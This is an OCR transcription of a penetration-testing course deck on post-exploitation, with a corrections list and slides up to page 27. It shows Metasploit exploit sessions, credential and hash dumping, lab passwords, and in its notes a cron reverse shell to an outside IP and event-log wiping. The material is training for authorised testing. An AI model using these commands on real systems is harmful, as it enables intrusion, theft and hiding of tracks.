# 4.5 Host & Network Penetration Testing: Post-Exploitation

| | |
| --- | --- |
| Source | `originals/5177d2eb-...-4.5_host__network_penetration_testing_post-exploitation.pdf` |
| Pages | 73 |
| Embedded screenshots | 186 |
| PDF producer | `Skia/PDF m152` (HeadlessChrome/152, letter) |
| Text layer | Page numbers and the repeated deck footer only |
| Method | `pdfimages -png -p` for the native captures, `pdftoppm -r 130` for page renders, then four piped OCR passes per image (grayscale psm 3, grayscale psm 6, 2x upscale psm 6, right-hand crop psm 6), keeping the highest-scoring pass. Every flag, hash, credential and IP was then read again from a 130 dpi or 400 dpi page render. |
| Format | Markdown, `## PAGE n` per page, one `**[n]**` block per embedded screenshot in placement order |

## Omitted (not learning content)

- Browser chrome, tab strips, address bars, bookmark bars and extension icons.
- Video player controls, progress bars and timestamps.
- Desktop panels, window title bars, terminal tab strips and clock widgets.
- INE branding, slide footers and the repeated deck title.
- Half-typed keystrokes and block cursors left at the end of captures (`ff`, `fj`, `Jj`, `_`).
- The lab activity panel boilerplate ("Please keep this window open", "Report an issue").

## Corrections / reconstruction (page by page)

- **p3** - The bullet glyphs are plus signs in the deck; reproduced as plain bullets.
- **p4** - The methodology diagram is a ring of eight numbered boxes. The OCR of the ring is unusable; the eight stages and their order were read from the diagram and from the four following pages, which list each stage with its sub-topics.
- **p8** - `nmap -sV 10.2.24.80`. The port table is printed in four separate columns by the terminal; re-joined here. `wmic qfe get Caption,Description,HotFixID,InstalledOn`.
- **p9** - The module path is `post/windows/gather/enum_logged_on_users`. The loot path is `20220210050855_default_10.2.22.30_host.users.activ_565046.txt`.
- **p13** - `netsh firewall show state` prints only the deprecation warning in the capture; the state table is below the visible area.
- **p14** - `msf5 exploit(windows/http/rejetto_hfs_exec) > set RHOSTS 10.2.19.62`. Stage size 180291 bytes.
- **p16** - The `tasklist /SVC` capture is column-wrapped; service lists are re-joined onto one line per process.
- **p17** - JAWS repository is `https://github.com/411Hall/JAWS` (OCR read `411HalWAWS`).
- **p18** - `msf6 exploit(windows/winrm/winrm_script_exec)`, `PASSWORD tinkerbell`, `FORCE_VBS true`. The `show_mount` table is re-joined.
- **p19** - `powershell.exe -ExecutionPolicy Bypass -File .\jaws-enum.ps1 -OutputFilename JAWS-Enum.txt`.
- **p20** - `/etc/issue` prints `Debian GNU/Linux 9 \n \l`.
- **p21** - `lscpu` is printed by the terminal as two columns; values are re-joined in order.
- **p23** - `/etc/passwd` spacing normalised to the standard `name:x:uid:gid:gecos:home:shell` form.
- **p24** - `w` is not installed on the target; the capture shows `bash: w: command not found`.
- **p26** - `/etc/hosts` IPv6 rows are printed with the address column clipped; only the legible rows are reproduced.
- **p27** - `ps aux | grep root` is run through the Metasploit `exec` helper, so the output is prefixed `[*] exec:`.
- **p30** - The TTY upgrade sequence spans two shells; the `python -c 'import pty; pty.spawn("/bin/bash")'` line is reproduced as typed.
- **p31** - `set target PSH` then `set target PSH\ (Binary)`; the backslash escape is part of the command.
- **p32** - The PowerShell stager is one long line; it is wrapped here at the terminal edge and marked as wrapped.
- **p33** - `psexec.py Administrator@10.4.21.189`, Impacket `v0.9.22.dev1+20200929.152157.fe642b24`, writable share `ADMIN$`, service `RPgH`.
- **p35** - WinLogon credentials `administrator:hello_123321`.
- **p36** - HTA URL `http://10.10.31.2:8080/Rv4eiCTge85UJ15.hta`.
- **p37** - `find / -not -type l -perm -o+w` is cut off at the right edge of the capture; only the visible part is reproduced.
- **p38** - `openssl passwd -1 -salt abc password` produces `$1$abc$BXBgpb9BZcZhxXLgbee.0s/`.
- **p39** - `find / -user root -perm -4000 -exec ls -ldb {} \;`.
- **p41** - `nmap -Pn -sS -A -p- target1.ine.local`, host `192.197.55.4`, `libssh 0.8.3`, MAC `02:42:C0:C5:37:04`. searchsploit returns `linux/remote/45638.py` and `linux/remote/46307.py`.
- **p42** - `FLAG1_a59a6cfaa3d0494191b966fd9a8318af` is the username field of a `/etc/passwd` row whose home directory is `/home/FLAG1_a59a6cfaa3d0494191b966fd9a8318af`. The row is printed with a space after the flag text in the capture; the flag itself has no space.
- **p43** - `FLAG2_87fb2628f36f41389a9a06933506957f` is a comment line in `/etc/group`. `FLAG3_0dec59c4c21c420bbe19ac7ea49a7542` is a file name in `/etc/cron.d`.
- **p44** - `FLAG4_cb65bbf9c1ed4da9b62aa1015f39ba97` is a comment line in `/etc/hosts`. Credentials file holds `john:Pass@john123`.
- **p45** - `sudo` is not installed on target2; both `sudo -l` attempts return `-bash: sudo: command not found`.
- **p46** - `strings` is not installed. The `openssl passwd -6` output is `$6$saltsalt$gUS4vRxXw.LziguQLCMU4wLBc5h0jtstJ8tfD1l2X1B5eekPK/b4xfKvcQG6bA/PrkFCmWMoWjYhUf6iV1YrFU.`
- **p47** - `FLAG5_683c47b49468434aab3e029b3d038e1a` in `/root/flag.txt`.
- **p48** - `nmap -sV 10.2.31.23`, HttpFileServer httpd 2.3, Windows Server 2008 R2 - 2012.
- **p49** - `exploit/windows/local/persistence_service`, `RETRY_TIME 5`, payload `windows/meterpreter/reverse_tcp`, `LPORT 4433`.
- **p50** - `nmap -sV 10.2.18.93`, BadBlue httpd 2.7, Windows 2016+ build 17763.
- **p52** - `run getgui -e -u alexis -p hacker_123321`; `xfreerdp /u:alexis /p:hacker_123321 /v:10.2.18.93`.
- **p53** - The cron line is `* * * * * /bin/bash -c 'bash -i >& /dev/tcp/192.166.95.2/1234 0>&1'`. The capture shows `crontab -i cron` and `crontab -1`; both are the same command with the flag rendered as a digit one.
- **p55** - `msf6 exploit(windows/http/badblue_passthru) > set RHOSTS 10.2.19.189`.
- **p57** - The privilege list is a single column of 23 names; reproduced as a list.
- **p58** - `hashdump` returns three accounts. `john --format=NT hashes.txt` cracks `password1 (bob)` and `password (Administrator)`.
- **p59** - `nmap -sS -Pn -A -p- target.ine.local`, host `10.5.25.118`, OpenSSH for Windows 9.5, computer name `WIN-GQ7PTVEC6HL`, product version 6.3.9600.
- **p60** - `hydra -l alice -P /usr/share/wordlists/metasploit/unix_passwords.txt ssh://target.ine.local` finds `princess1`. ED25519 fingerprint `SHA256:tOW1vEytMpPsHk2Vr/ymgLKRcnQHLwz2i25xQwC+0ZU`. `FLAG1` is `777fe287382646c7a641a5eb3ae1e2aa`.
- **p62** - 30 hashes in `hashdump.txt`. John cracks `princess1 (alice)` and `orange (david)`, leaving 28 uncracked.
- **p63** - `PrintSpoofer.exe -i -c cmd` prints `[+] Found privilege: SeImpersonatePrivilege` and `[+] Named pipe listening...`.
- **p64** - `FLAG3` is `d62fe23a8a644defbd21fd3d0d8206ed` in `C:\Windows\System32\config\flag3.txt`.
- **p66** - `FLAG4` is `0ba30cb2a2874f169f90465db0d36616` after `icacls flag /remove:d "NT AUTHORITY\SYSTEM"`.
- **p67** - The hash-prefix table lists `$1` MD5, `$2` Blowfish, `$5` SHA-256, `$6` SHA-512.
- **p68** - `nmap -sV 192.234.199.3`, ProFTPD 1.3.3c, MAC `02:42:C0:EA:C7:03`. The shadow hash is `$6$sgewtGbw$ihhoUYASuXTh7Dmw0adpC7a3fBGkf9hkOQCffBQRMIF8/0w6g/Mh4jMWJ0yEFiZyqVQhZ4.vuS8X0yq.hLQBb.`
- **p69** - `auxiliary/analyze/crack_linux` with `set SHA512 true`.
- **p70** - The pivoting diagram is redrawn as ASCII in the guide; the original is two overlapping circles labelled Attacker 192.168.1.2, Victim 1 192.168.1.3 / 10.10.10.2, Victim 2 10.10.10.3.
- **p71** - `run autoroute -s 10.0.29.0/20` adds a route via `10.0.29.148`.
- **p72** - `portfwd add -l 1234 -p 80 -r 10.0.29.96`; `nmap -sV -p 1234 localhost` reports BadBlue httpd 2.7.
- **p73** - `clearev` wipes 165 Application, 764 System and 2558 Security records.

## PAGE 1

**[1]** Course topics slide.

- Introduction To Post-Exploitation
- Windows Local Enumeration
- Linux Local Enumeration
- Transferring Files To Windows & Linux Targets
- Upgrading Shells
- Windows Privilege Escalation
- Linux Privilege Escalation
- Windows Persistence
- Linux Persistence
- Dumping & Cracking Windows Hashes
- Dumping & Cracking Linux Hashes
- Pivoting
- Clearing Your Tracks

## PAGE 2

**[1]** Learning objectives.

- Students will get an introduction to the post-exploitation phase of a penetration test.
- Students will learn how to perform and automate local enumeration on Windows & Linux systems.
- Students will learn how to transfer files to Windows & Linux targets.
- Students will get an understanding of how to upgrade shells.
- Students will learn how to elevate privileges on both Windows & Linux systems.
- Students will learn how to establish persistence on both Windows & Linux systems.
- Students will learn how to dump & crack Windows & Linux user account hashes.
- Students will learn how to pivot onto other systems on the target network.
- Students will learn how to clear their tracks on both Windows & Linux targets.

## PAGE 3

**[1]** Post-Exploitation.

- Post-exploitation is the final phase of the penetration testing process and consists of the tactics, techniques and procedures that attackers/adversaries undertake after obtaining initial access on a target system.
- In other words, post-exploitation involves what you do or have to do once you gain an initial foothold on the target system.
- Post-exploitation will differ based on the target operating system as well as the target infrastructure.

**[2]** Post-Exploitation.

- The post-exploitation techniques and tools that you can use will depend on what kind of access you have on the system you have compromised as well as how stealthy you have to be.
- This ultimately means that you will need to utilize different techniques and tools based on the target operating system and its configuration.
- The post-exploitation techniques you can run against the target will need to abide by the rules of engagement agreed upon with the client you are performing the pentest for.

Note: When running post-exploitation techniques, you need to be sure that you have the necessary permissions and rights to modify services, system configurations, perform privilege escalation, delete logs etc.

## PAGE 4

**[1]** Post-Exploitation Methodology.

- In order to perform a thorough and complete post-exploitation phase, we need to utilize a structured methodology that encompasses the most important stages of post-exploitation that can be applied during engagements.
- This structured, methodological approach ensures that we do not skip/overlook important phases of the post-exploitation phase in addition to providing us with trackable objectives based on each stage.

**[2]** Diagram: eight numbered stages arranged in a ring around the label POST-EXPLOITATION METHODOLOGY.

1. Local Enumeration
2. Transferring Files
3. Upgrading Shells
4. Privilege Escalation
5. Persistence
6. Dumping & Cracking Hashes
7. Pivoting
8. Clearing Tracks

## PAGE 5

**[1]** Stage 1, Local Enumeration.

- Enumerating System Information
- Enumerating Users And Groups
- Enumerating Network Information
- Enumerating Services
- Automating Local Enumeration

**[2]** Stage 2, Transferring Files.

- Setting Up A Web Server With Python
- Transferring Files To Windows Targets
- Transferring Files To Linux Targets

## PAGE 6

**[1]** Stage 3, Upgrading Shells.

- Upgrading Command Shells To Meterpreter
- Spawning TTY Shells

**[2]** Stage 4, Privilege Escalation.

- Identifying PrivEsc Vulns
- Windows PrivEsc
- Linux PrivEsc

**[3]** Stage 5, Persistence.

- Setting Up Persistence On Windows
- Setting Up Persistence On Linux

## PAGE 7

**[1]** Stage 6, Dumping & Cracking Hashes.

- Dumping & Cracking Windows Hashes
- Dumping & Cracking Linux Hashes

**[2]** Stage 7, Pivoting.

- Internal Network Recon
- Pivoting

**[3]** Stage 8, Clearing Your Tracks.

- Clearing your Tracks On Windows & Linux

## PAGE 8

**[1]** Enumerating System Information.

- After gaining initial access to a target system, it is always important to learn more about the system like, what OS is running as well as the OS version. This information is very useful as it gives us an idea of what we can do and what type of exploits we can run.
- What are we looking for?
  - Hostname
  - OS Name (Windows 7, 8 etc)
  - OS Build & Service Pack (Windows 7 SP1 7600)
  - OS Architecture (x64/x86)
  - Installed updates/Hotfixes

**[2]** Terminal.

```text
root@attackdefense:~# nmap -sV 10.2.24.80

Starting Nmap 7.70 ( https://nmap.org ) at 2022-02-10 04:27 IST
Nmap scan report for 10.2.24.80
Host is up (0.0028s latency).
Not shown: 990 closed ports

PORT      STATE SERVICE       VERSION
80/tcp    open  http          HttpFileServer httpd 2.3
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Microsoft Windows Server 2008 R2 - 2012 microsoft-ds
3389/tcp  open  ssl/ms-wbt-server?
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49163/tcp open  msrpc         Microsoft Windows RPC

Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/
Nmap done: 1 IP address (1 host up) scanned in 77.10 seconds
root@attackdefense:~# searchsploit |
```

**[3]** Terminal.

```text
C:\hfs>wmic qfe get Caption,Description,HotFixID,InstalledOn

Caption                                      Description      HotFixID   InstalledOn
http://support.microsoft.com/?kbid=2894856   Security Update  KB2894856  10/15/2014
http://support.microsoft.com/?kbid=2896496   Update           KB2896496  6/20/2014
http://support.microsoft.com/?kbid=2919355   Update           KB2919355  3/18/2014
http://support.microsoft.com/?kbid=2919442   Update           KB2919442  3/18/2014
http://support.microsoft.com/?kbid=2934520   Update           KB2934520  1/13/2015
http://support.microsoft.com/?kbid=2938066   Update           KB2938066  7/10/2014
```

## PAGE 9

**[1]** Enumerating Users & Groups.

- After gaining initial access to a target system, it is always important to learn more about the system like, what user account you have access to and other user accounts on the system.
- What are we looking for?
  - Current user & privileges
  - Additional user information
  - Other users on the system
  - Groups
  - Members of the built-in administrator group

**[2]** Terminal.

```text
msf5 post(windows/gather/enum_logged_on_users) > set SESSION 1
SESSION => 1
msf5 post(windows/gather/enum_logged_on_users) > run

Running against session 1

Current Logged Users
====================

 SID                                            User
 ---                                            ----
 S-1-5-21-2563855374-3215282501-1490390052-500 WIN-OMCNBKR66MN\Administrator

[+] Results saved in: /root/.msf4/loot/20220210050855_default_10.2.22.30_host.users.activ_565046.txt

Recently Logged Users
=====================

 SID                                            Profile Path
 ---                                            ------------
 S-1-5-18                                       %systemroot%\system32\config\systemprofile
 S-1-5-19                                       C:\Windows\ServiceProfiles\LocalService
 S-1-5-20                                       C:\Windows\ServiceProfiles\NetworkService
 S-1-5-21-2563855374-3215282501-1490390052-500 C:\Users\Administrator
```

**[3]** Terminal.

```text
C:\hfs>whoami /priv

PRIVILEGES INFORMATION
======================

Privilege Name                  Description                               State
=============================== ========================================= ========
SeIncreaseQuotaPrivilege        Adjust memory quotas for a process        Enabled
SeSecurityPrivilege             Manage auditing and security log          Enabled
SeTakeOwnershipPrivilege        Take ownership of files or other objects  Enabled
SeLoadDriverPrivilege           Load and unload device drivers            Enabled
```

## PAGE 10

**[1]** Terminal.

```text
C:\hfs>query user

 USERNAME              SESSIONNAME        ID  STATE   IDLE TIME  LOGON TIME
>administrator         console             1  Active      none   2/9/2022 11:21 PM
```

**[2]** Terminal.

```text
C:\hfs>net users

User accounts for \\WIN-OMCNBKR66MN

-------------------------------------------------------------------------------
Administrator            Guest
The command completed successfully.
```

**[3]** Terminal.

```text
C:\hfs>net user administrator

User name                    Administrator
Full Name
Comment                      Built-in account for administering the computer/domain
User's comment
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            9/10/2020 9:10:03 AM
Password expires             Never
Password changeable          9/10/2020 9:10:03 AM
Password required            Yes
User may change password     Yes
```

## PAGE 11

**[1]** Terminal.

```text
C:\hfs>net localgroup

Aliases for \\WIN-OMCNBKR66MN

-------------------------------------------------------------------------------
*Access Control Assistance Operators
*Administrators
*Backup Operators
*Certificate Service DCOM Access
*Cryptographic Operators
*Distributed COM Users
*Event Log Readers
*Guests
*Hyper-V Administrators
*IIS_IUSRS
```

**[2]** Terminal.

```text
C:\hfs>net localgroup administrators

Alias name     administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
The command completed successfully.
```

## PAGE 12

**[1]** Enumerating Network Information.

- What are we looking for?
  - Current IP address & network adapter
  - Internal networks
  - TCP/UDP services running and their respective ports
  - Other hosts on the network
  - Routing table
  - Windows Firewall state

**[2]** Terminal.

```text
C:\hfs>route print
```

The routing table is below the visible area of the capture.

**[3]** Terminal.

```text
C:\hfs>arp -a

Interface: 10.2.20.137 --- 0xc
  Internet Address      Physical Address      Type
  10.2.16.1             02-08-7c-d8-24-82     dynamic
  10.2.31.255           ff-ff-ff-ff-ff-ff     static
  169.254.169.254       02-08-7c-d8-24-82     dynamic
  224.0.0.22            01-00-5e-00-00-16     static
  224.0.0.252           01-00-5e-00-00-fc     static
```

## PAGE 13

**[1]** Terminal.

```text
C:\hfs>netstat -ano

Active Connections

  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:80             0.0.0.0:0              LISTENING       2440
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       760
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       1544
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
```

**[2]** Terminal.

```text
C:\hfs>netsh firewall show state

IMPORTANT: "netsh firewall" is deprecated;
use "netsh advfirewall firewall" instead.
```

**[3]** Enumerating Processes & Services.

- After gaining initial access to a target system, it is always important to learn more about the system like, what processes, services and scheduled tasks are currently running.
- What are we looking for?
  - Running processes & services
  - Scheduled tasks
- A process is an instance of a running executable (.exe) or program.
- A service is a process which runs in the background and does not interact with the desktop.

## PAGE 14

**[1]** Terminal.

```text
msf5 exploit(windows/http/rejetto_hfs_exec) > set RHOSTS 10.2.19.62
RHOSTS => 10.2.19.62
msf5 exploit(windows/http/rejetto_hfs_exec) > exploit

[*] Started reverse TCP handler on 10.10.5.2:4444
[*] Using URL: http://0.0.0.0:8080/chKZOns8ZYUOKE
[*] Local IP: http://10.10.5.2:8080/chKZOns8ZYUOKE
[*] Server started.
[*] Sending a malicious request to /
[*] Payload request received: /chKZOns8ZYUOKE
[*] Sending stage (180291 bytes) to 10.2.19.62
[*] Meterpreter session 1 opened (10.10.5.2:4444 -> 10.2.19.62:49202) at 2022-02-11 05:18:42 +0530
[!] Tried to delete %TEMP%\yUsXAp.vbs, unknown result
[*] Server stopped.
```

**[2]** Terminal.

```text
meterpreter > ps

Process List
============

 PID    PPID   Name                  Arch  Session  User                          Path
 ---    ----   ----                  ----  -------  ----                          ----
 0      0      [System Process]
 4      0      System                x64   0
 56     660    svchost.exe           x64   0        NT AUTHORITY\NETWORK SERVICE  C:\Windows\System32\svchost.exe
 352    4      smss.exe              x64   0
 496    488    csrss.exe             x64   0
 500    724    WmiPrvSE.exe          x64   0        NT AUTHORITY\NETWORK SERVICE  C:\Windows\System32\wbem\WmiPrvSE.exe
 560    552    csrss.exe             x64   1
 568    488    wininit.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\wininit.exe
 596    552    winlogon.exe          x64   1        NT AUTHORITY\SYSTEM           C:\Windows\System32\winlogon.exe
 660    568    services.exe          x64   0
 668    568    lsass.exe             x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\lsass.exe
 724    660    svchost.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\svchost.exe
```

**[3]** Terminal.

```text
meterpreter > pgrep explorer.exe
2176
```

## PAGE 15

**[1]** Terminal.

```text
C:\Windows\system32>net start

These Windows services are started:

   Amazon SSM Agent
   Application Experience
   AWS Lite Guest Agent
   Background Tasks Infrastructure Service
   Base Filtering Engine
   Certificate Propagation
   CNG Key Isolation
   COM+ Event System
   Cryptographic Services
   DCOM Server Process Launcher
   Device Setup Manager
```

**[2]** Terminal.

```text
C:\Windows\system32>wmic service list brief

ExitCode  Name               ProcessId  StartMode  State    Status
0         AeLookupSvc        908        Manual     Running  OK
1077      ALG                0          Manual     Stopped  OK
0         AmazonSSMAgent     1068       Auto       Running  OK
1077      AppIDSvc           0          Manual     Stopped  OK
1077      Appinfo            0          Manual     Stopped  OK
1077      AppMgmt            0          Manual     Stopped  OK
1077      AppReadiness       0          Manual     Stopped  OK
1077      AppXSvc            0          Manual     Stopped  OK
```

## PAGE 16

**[1]** Terminal.

```text
C:\Windows\system32>tasklist /SVC

Image Name                     PID Services
========================= ======== ============================================
System Idle Process              0 N/A
System                           4 N/A
smss.exe                       352 N/A
csrss.exe                      496 N/A
csrss.exe                      560 N/A
wininit.exe                    568 N/A
winlogon.exe                   596 N/A
services.exe                   660 N/A
lsass.exe                      668 KeyIso, SamSs
svchost.exe                    724 BrokerInfrastructure, DcomLaunch, LSM,
                                   PlugPlay, Power, SystemEventsBroker
svchost.exe                    764 RpcEptMapper, RpcSs
dwm.exe                        848 N/A
svchost.exe                    860 Dhcp, EventLog, lmhosts, Wcmsvc
svchost.exe                    908 AeLookupSvc, CertPropSvc, DsmSvc, gpsvc,
                                   IKEEXT, iphlpsvc, LanmanServer, ProfSvc,
                                   Schedule, SENS, SessionEnv,
                                   ShellHWDetection, Themes, Winmgmt
```

**[2]** Text plus terminal.

Another important piece of information to enumerate is the list of scheduled tasks on the Windows target, this can be done by running the following command:

Command:

```text
schtasks /query /fo LIST
```

As shown in the following screenshot, the preceding command will enumerate all of the scheduled tasks configured to run on the target system.

```text
C:\Windows\system32>schtasks /query /fo LIST

Folder: \
HostName:                             WIN-OMCNBKR66MN
TaskName:                             \Ec2ConfigMonitorTask
Next Run Time:                        N/A
Status:                               Ready
Logon Mode:                           Interactive/Background

HostName:                             WIN-OMCNBKR66MN
TaskName:                             \Ec2ConfigMonitorTask
Next Run Time:                        N/A
Status:                               Ready
Logon Mode:                           Interactive/Background

HostName:                             WIN-OMCNBKR66MN
TaskName:                             \Optimize Start Menu Cache Files-S-1-5-21-2563855374-3215282501-1490390052-500
Next Run Time:                        N/A
Status:                               Disabled
Logon Mode:                           Interactive only
```

## PAGE 17

**[1]** Automating Windows Local Enumeration.

- In addition to performing local enumeration manually, we can also automate the process with the help of a few scripts and MSF modules.
- While local enumeration techniques/commands are important to know, as a penetration tester, you will need to be time efficient. As a result, you will need to learn how to utilize various automated enumeration scripts.
- In addition to automating the process of enumerating information like system information, users & groups etc, these automated enumeration scripts will also provide you with additional information regarding the target system like; privilege escalation vulnerabilities, locally stored passwords etc.

**[2]** Windows Local Enum Scripts.

- JAWS - Just Another Windows (Enum) Script - JAWS is PowerShell script designed to help penetration testers (and CTFers) quickly identify potential privilege escalation vectors on Windows systems. It is written using PowerShell 2.0 so 'should' run on every Windows version since Windows 7.
- GitHub Repo: https://github.com/411Hall/JAWS

**[3]** Terminal.

```text
root@attackdefense:~# nmap -sV -p 5985 10.2.21.181

Starting Nmap 7.91 ( https://nmap.org ) at 2022-02-12 05:17 IST
Nmap scan report for 10.2.21.181
Host is up (0.0029s latency).

PORT     STATE SERVICE VERSION
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)

Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

## PAGE 18

**[1]** Terminal.

```text
msf6 exploit(windows/winrm/winrm_script_exec) > set RHOSTS 10.2.21.181
RHOSTS => 10.2.21.181
msf6 exploit(windows/winrm/winrm_script_exec) > set USERNAME administrator
USERNAME => administrator
msf6 exploit(windows/winrm/winrm_script_exec) > set PASSWORD tinkerbell
PASSWORD => tinkerbell
msf6 exploit(windows/winrm/winrm_script_exec) > set FORCE_VBS true
FORCE_VBS => true
msf6 exploit(windows/winrm/winrm_script_exec) > exploit
```

**[2]** Terminal.

```text
meterpreter > show_mount

Mounts / Drives
===============

Name  Type   Size (Total)  Size (Free)  Mapped to
----  ----   ------------  -----------  ---------
C:\   fixed      30.00 GiB    15.88 GiB

Total mounts/drives: 1

meterpreter > background
Backgrounding session 1...

msf6 exploit(windows/winrm/winrm_script_exec) > search win_privs

Matching Modules
================

   #  Name                           Disclosure Date  Rank    Check  Description
   -  ----                           ---------------  ----    -----  -----------
   0  post/windows/gather/win_privs                   normal  No     Windows Gather Privileges Enumeration
```

**[3]** Terminal.

```text
msf6 post(windows/gather/win_privs) > set SESSION 1
SESSION => 1
msf6 post(windows/gather/win_privs) > run

Current User
============

 Is Admin  Is System  Is In Local Admin Group  UAC Enabled  Foreground ID  UID
 --------  ---------  -----------------------  -----------  -------------  ---
 True      True       True                     False        1              NT AUTHORITY\SYSTEM

Windows Privileges
==================

 Name
 ----
 SeAssignPrimaryTokenPrivilege
 SeAuditPrivilege
 SeBackupPrivilege
 SeChangeNotifyPrivilege
 SeCreateGlobalPrivilege
 SeCreatePagefilePrivilege
 SeCreatePermanentPrivilege
```

## PAGE 19

**[1]** Terminal.

```text
msf6 post(windows/gather/enum_applications) > use 0
msf6 post(windows/gather/enum_applications) > set SESSION 1
SESSION => 1
msf6 post(windows/gather/enum_applications) > run

[*] Enumerating applications installed on SERVER

Installed Applications
======================

 Name                          Version
 ----                          -------
 AWS PV Drivers                8.3.4
 AWS Tools for Windows         3.15.1110
 Amazon SSM Agent              2.3.1319.9
 aws-cfn-bootstrap             1.4.33
```

**[2]** Terminal.

```text
C:\Temp>powershell.exe -ExecutionPolicy Bypass -File .\jaws-enum.ps1 -OutputFilename JAWS-Enum.txt
```

**[3]** Enumerating System Information (Linux).

- After gaining initial access to a target system, it is always important to learn more about the system like, what OS is running as well as the OS version. This information is very useful as it gives us an idea of what we can do and what type of exploits we can run.
- What are we looking for?
  - Hostname
  - Distribution & distribution release version
  - Kernel version & architecture
  - CPU information
  - Disk information & mounted drives
  - Installed packages/software

## PAGE 20

**[1]** Terminal.

```text
root@victim-1:~# hostname
victim-1
root@victim-1:~# cat /etc/issue
Debian GNU/Linux 9 \n \l
root@victim-1:~# cat /etc/*release
PRETTY_NAME="Debian GNU/Linux 9 (stretch)"
NAME="Debian GNU/Linux"
VERSION_ID="9"
VERSION="9 (stretch)"
ID=debian
HOME_URL="https://www.debian.org/"
SUPPORT_URL="https://www.debian.org/support"
```

**[2]** Terminal.

```text
root@victim-1:~# uname -a
Linux victim-1 5.4.0-94-generic #106-Ubuntu SMP Thu Jan 6 23:58:14 UTC 2022 x86_64 GNU/Linux
root@victim-1:~# uname -r
5.4.0-94-generic
root@victim-1:~# env
LANG=C
USER=root
PWD=/root
HOME=/root
```

## PAGE 21

**[1]** Terminal.

```text
root@victim-1:~# lscpu
Architecture:          x86_64
CPU op-mode(s):        32-bit, 64-bit
Byte Order:            Little Endian
CPU(s):                48
On-line CPU(s) list:   0-47
Thread(s) per core:    1
Core(s) per socket:    48
Socket(s):             1
NUMA node(s):          1
Vendor ID:             AuthenticAMD
CPU family:            23
Model:                 1
Model name:            AMD EPYC 7601 32-Core Processor
Stepping:              2
CPU MHz:               199.924
BogoMIPS:              4399.84
Hypervisor vendor:     KVM
Virtualization type:   full
L1d cache:             64K
L1i cache:             64K
L2 cache:              512K
L3 cache:              16384K
```

## PAGE 22

**[1]** Terminal.

```text
root@victim-1:~# df -h

Filesystem      Size  Used Avail Use% Mounted on
overlay         1.9T  1.6T  189G  90% /
tmpfs            64M     0   64M   0% /dev
tmpfs            48G     0   48G   0% /sys/fs/cgroup
shm              64M     0   64M   0% /dev/shm
/dev/sda        1.9T  1.6T  189G  90% /etc/hosts
udev             48G     0   48G   0% /dev/tty
tmpfs            48G     0   48G   0% /proc/acpi
```

**[2]** Enumerating Users & Groups (Linux).

- After gaining initial access to a target system, it is always important to learn more about the system like, what user account you have access to and other user accounts on the system.
- What are we looking for?
  - Current user & privileges
  - Other users on the system
  - Groups

## PAGE 23

**[1]** Terminal.

```text
root@victim-1:~# groups root
root : root
root@victim-1:~# cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
```

**[2]** Terminal.

```text
root@victim-1:~# useradd bob -s /bin/bash
```

**[3]** Note.

The -m (--create-home) option tells Linux to automatically create a home directory (typically /home/username) for the new user, whereas running useradd without -m skips creating that directory by default on most distributions.

**[4]** Terminal.

```text
root@victim-1:~# groups
root
root@victim-1:~# groups bob
bob : bob
```

## PAGE 24

**[1]** Terminal.

```text
root@victim-1:~# groups
root
root@victim-1:~# groups bob
bob : bob
root@victim-1:~# usermod -aG root bob
root@victim-1:~# groups bob
bob : bob root
root@victim-1:~# w
bash: w: command not found
root@victim-1:~# who
root@victim-1:~# last
```

## PAGE 25

**[1]** Terminal.

```text
root@victim-1:~# lastlog

Username         Port     From             Latest
```

**[2]** Enumerating Network Information (Linux).

- What are we looking for?
  - Current IP address & network adapter
  - Internal networks
  - TCP/UDP services running and their respective ports
  - Other hosts on the network

**[3]** Terminal.

```text
root@victim-1:~# cat /etc/networks
default         0.0.0.0
loopback        127.0.0.0
link-local      169.254.0.0
```

## PAGE 26

**[1]** Terminal.

```text
root@victim-1:~/vsftpd-2.3.4# cat /etc/hostname
victim-1
root@victim-1:~/vsftpd-2.3.4# cat /etc/hosts
127.0.0.1       localhost
::1             localhost ip6-localhost ip6-loopback
fe00::0         ip6-localnet
ff00::0         ip6-mcastprefix
ff02::1         ip6-allnodes
ff02::2         ip6-allrouters
```

**[2]** Terminal.

```text
root@victim-1:~/vsftpd-2.3.4# cat /etc/resolv.conf
search members.linode.com
nameserver 127.0.0.11
```

**[3]** Enumerating Processes & Cron Jobs.

- After gaining initial access to a target system, it is always important to learn more about the system like, what processes, services and scheduled tasks are currently running.
- What are we looking for?
  - Running services
  - Cron Jobs

## PAGE 27

**[1]** Terminal.

```text
msf5 exploit(unix/ftp/vsftpd_234_backdoor) > ps aux | grep root
[*] exec: ps aux | grep root

root         1  0.0  0.0   2384   756 ?        Ss   00:58   0:00 /bin/sh /startup.sh
root        19  0.1  0.0 105924 21220 ?        Sl   00:59   6:02 /usr/local/bin/ttyd -p 45654 bash
root        21  0.0  0.0   3812  3180 pts/0    Ss   01:09   0:00 bash
root        31  2.9  0.2 1137184 221876 pts/0 Sl+  01:18   9:12 ruby /usr/bin/msfconsole
root       204  0.0  0.0   2384   760 pts/0    S+   01:25   0:00 sh -c ps aux | grep root
```

**[2]** Terminal.

```text
